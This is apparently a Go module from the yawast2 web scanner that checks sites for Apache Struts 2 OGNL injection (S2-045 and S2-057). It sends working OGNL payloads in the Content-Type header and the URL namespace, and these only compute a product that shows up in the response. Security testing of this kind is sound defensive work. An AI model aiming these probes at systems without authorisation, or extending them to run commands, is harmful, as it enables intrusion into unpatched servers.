package apps

import (
	"context"
	"fmt"
	"net/http"
	"net/url"
	"path"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Struts{}) }

const (
	ruleStrutsS2045 = "app.struts.cve-2017-5638"
	ruleStrutsS2057 = "app.struts.cve-2018-11776"

	// maxStrutsURLs bounds the action URLs tried.
	maxStrutsURLs = 6
	// strutsHeader is the response header S2-045's probe adds.
	strutsHeader = "X-Yawast-Struts"
)

// Struts checks Apache Struts 2 for two OGNL injections, each shown by
// OGNL computing a product the response then carries; nothing else runs:
//
//   - S2-045 (CVE-2017-5638; 2.3.5 to 2.3.31, 2.5 to 2.5.10): the
//     multipart parser puts a Content-Type it can't parse into an error
//     message it evaluates as OGNL. The probe's Content-Type adds a
//     response header holding the product.
//   - S2-057 (CVE-2018-11776; to 2.3.34, 2.5 to 2.5.16): an action
//     without a namespace, with alwaysSelectFullNamespace, takes its
//     namespace from the URL and evaluates it as OGNL in a redirect or
//     chain result. The probe puts ${a*b} where the namespace goes in the
//     site's action URLs; the redirect (or page) shows the product.
//
// It runs where the collected pages show Java, on the target and the
// site's .action and .do URLs (a few). Validated on 2.3.30 (S2-045), the
// 2.3.34 showcase with action chaining (S2-057), and 2.5.25 in
// test/labs/struts.
type Struts struct{}

func (Struts) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.struts",
		Name: "Apache Struts 2 OGNL injection (S2-045, S2-057)",
		Description: "On Java sites, sends the target and the site's .action URLs a Content-Type whose OGNL adds a " +
			"response header holding a product (S2-045), and ${a*b} as the namespace of action URLs (S2-057); the " +
			"product in the response shows the expression ran. Nothing else runs.",
		Phase:         engine.PhaseActive,
		Requires:      []engine.Requirement{stack.Shows(stack.Language, "java")},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "struts", "java", "rce", "injection"},
		Rules:         []string{ruleStrutsS2045, ruleStrutsS2057},
	}
}

// strutsURLs are the target and the site's action URLs.
func strutsURLs(env *engine.Env) []*url.URL {
	out := []*url.URL{env.Target}
	seen := map[string]bool{env.Target.Path: true}
	for _, ex := range pages(env) {
		u := ex.Request.URL
		p := strings.ToLower(u.Path)
		if len(out) >= maxStrutsURLs || seen[u.Path] || (!strings.HasSuffix(p, ".action") && !strings.HasSuffix(p, ".do")) {
			continue
		}
		seen[u.Path] = true
		c := *u
		c.RawQuery, c.Fragment = "", ""
		out = append(out, &c)
	}
	return out
}

func (Struts) Run(ctx context.Context, env *engine.Env) error {
	urls := strutsURLs(env)
	found45 := false
	for _, u := range urls {
		if ctx.Err() != nil {
			return ctx.Err()
		}
		if !found45 {
			found45 = s2045(ctx, env, u)
		}
	}
	for _, u := range urls { // action URLs: the namespace goes before the action
		if ctx.Err() != nil {
			return ctx.Err()
		}
		if p := strings.ToLower(u.Path); !strings.HasSuffix(p, ".action") && !strings.HasSuffix(p, ".do") {
			continue
		}
		if s2057(ctx, env, u) {
			break
		}
	}
	return nil
}

// s2045 sends u a Content-Type whose OGNL adds a header with a product.
func s2045(ctx context.Context, env *engine.Env, u *url.URL) bool {
	a, b := airflowFactor(), airflowFactor()
	want := fmt.Sprintf("yawast-%d", a*b)
	ct := fmt.Sprintf("%%{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('%s','yawast-'+(%d*%d))}.multipart/form-data", strutsHeader, a, b)
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, u.String(), nil)
	if err != nil {
		return false
	}
	req.Header.Set("Content-Type", ct)
	ex, err := env.HTTP.Do(req)
	if err != nil || ex.Response.Header.Get(strutsHeader) != want {
		return false
	}
	emitStruts(env, ruleStrutsS2045, ex, u, "Content-Type", "header", ct, want,
		"the response carried "+strutsHeader+": "+want+", which the Content-Type's OGNL computed")
	return true
}

// s2057 puts ${a*b} in u's namespace: /a/b/name.action becomes
// /${a*b}/name.action (the action without a namespace).
func s2057(ctx context.Context, env *engine.Env, u *url.URL) bool {
	a, b := airflowFactor(), airflowFactor()
	product := strconv.FormatInt(a*b, 10)
	probe := *u
	expr := fmt.Sprintf("${%d*%d}", a, b)
	probe.Path = "/" + expr + "/" + path.Base(u.Path)
	probe.RawPath = "/" + url.PathEscape(expr) + "/" + path.Base(u.Path)
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, probe.String(), nil)
	if err != nil {
		return false
	}
	ex, err := env.HTTP.Do(req)
	if err != nil {
		return false
	}
	loc := ex.Response.Header.Get("Location")
	if !strings.Contains(loc, "/"+product+"/") {
		return false
	}
	emitStruts(env, ruleStrutsS2057, ex, &probe, "namespace", "path", expr, product,
		"the redirect went to "+loc+": the namespace's OGNL computed "+product)
	return true
}

func emitStruts(env *engine.Env, rule string, ex *httpx.Exchange, u *url.URL, param, in, payload, highlight, how string) {
	ev := ex.Evidence()
	ev.Payload = payload
	ev.Highlight = highlight
	ev.Data = map[string]string{"shown": how}
	env.Emit(finding.Finding{RuleID: rule, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: u.String(), Method: http.MethodGet, Parameter: param, ParameterIn: in},
		Evidence: ev})
}
